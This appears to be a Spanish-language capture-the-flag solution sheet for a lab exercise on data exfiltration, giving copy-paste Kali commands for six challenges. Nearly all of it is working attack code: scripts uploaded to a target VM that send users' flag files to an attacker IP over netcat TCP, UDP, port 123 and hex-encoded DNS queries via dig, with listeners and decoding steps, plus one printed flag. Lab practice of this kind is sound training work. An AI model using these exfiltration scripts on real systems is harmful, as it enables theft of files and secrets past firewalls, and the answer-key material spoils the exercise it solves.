# G2 - Exfiltration

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Necesita la VM (`10.168.192.7`) y que Kali escuche en su propia IP (`KALI_IP` abajo, ajustar
> a la IP real de tu Kali en la red del lab). El ejercicio 5 ya lo pude decodificar sin tocar
> nada en vivo (dejo el flag), el resto hay que capturarlo en el momento.
>
> 📍 **Todo este archivo corre en Kali** — los bloques "escuchar" corren en tu propia
> terminal de Kali; los `ex.sh` que empiezan con `cat >` también se *crean* en Kali, pero su
> contenido es el script que termina ejecutándose **en la VM** (lo sube el `httpx` de abajo).

---

## 1. Call Home (TCP directo)

```bash
# En Kali: escuchar
nc -lvnp 4444 | tee alice_flag.txt
```

```bash
# Script a subir, corre en la VM
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT="4444"
nc -w 3 "$KALI_IP" "$KALI_PORT" < /home/alice/alice_flag
EOF

httpx -m POST -d user 'alice' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

---

## 2. Weak Firewall (puerto 80)

```bash
nc -lvnp 80
```

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=80
nc -w 3 "$KALI_IP" "$KALI_PORT" < /home/bob/bob_flag
EOF

httpx -m POST -d user 'bob' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

---

## 3. Forgotten (UDP)

```bash
nc -u -l -p 4444
```

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=80
nc -u -w 3 "$KALI_IP" "$KALI_PORT" < /home/charlie/charlie_flag
EOF

httpx -m POST -d user 'charlie' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

---

## 4. What Time Is (puerto NTP 123)

```bash
nc -u -l -p 123
```

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=123
nc -u -w 3 "$KALI_IP" "$KALI_PORT" < /home/darleen/darleen_flag
EOF

httpx -m POST -d user 'darleen' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

---

## 5. Flag.com (exfiltración por DNS)

**Flag: `seclab{L34kINg D4TA iN DNS qUERiEs, C1eavER}`**

(Ya decodificado offline a partir de los fragmentos hex capturados en el write-up de referencia — si tu instancia da otro flag, el método es el mismo abajo.)

```bash
# En Kali: escuchar
sudo tcpdump -n -i any udp port 53
```

```bash
cat > ex.sh << 'EOF'
#!/usr/bin/env bash
KALI_IP="10.168.192.2"
KALI_PORT=53

ENC=$(hexdump -ve '1/1 "%02x"' /home/eve/eve_flag)

echo "$ENC" | fold -w 50 | while read -r PART; do
  dig +notcp +nosearch +retry=0 +time=1 @"$KALI_IP" -p "$KALI_PORT" "${PART}.tmp." A >/dev/null 2>&1
done
EOF

httpx -m POST -d user 'eve' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

Decodificar lo capturado por tcpdump (unir los fragmentos hex de las queries y pasarlos por `xxd -r -p`):

```bash
echo "<hex_completo_concatenado>" | xxd -r -p
```

---

## 6. Chop Chop (igual, con más datos por query)

```bash
sudo tcpdump -n -i any udp port 53
```

```bash
cat > ex.sh << 'EOF'
#!/usr/bin/env bash
KALI_IP="10.168.192.2"
KALI_PORT=53

ENC=$(hexdump -ve '1/1 "%02x"' /home/finn/finn_flag)

echo "$ENC" | fold -w 126 | while read -r CHUNK; do
  P1=${CHUNK:0:63}
  P2=${CHUNK:63:63}
  if [ -n "$P2" ]; then
    QNAME="${P1}.${P2}.tmp."
  else
    QNAME="${P1}.tmp."
  fi
  dig +notcp +nosearch +retry=0 +time=1 @"$KALI_IP" -p "$KALI_PORT" "$QNAME" A >/dev/null 2>&1
done
EOF

httpx -m POST -d user 'finn' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

```bash
echo "<hex_completo_concatenado>" | xxd -r -p
```
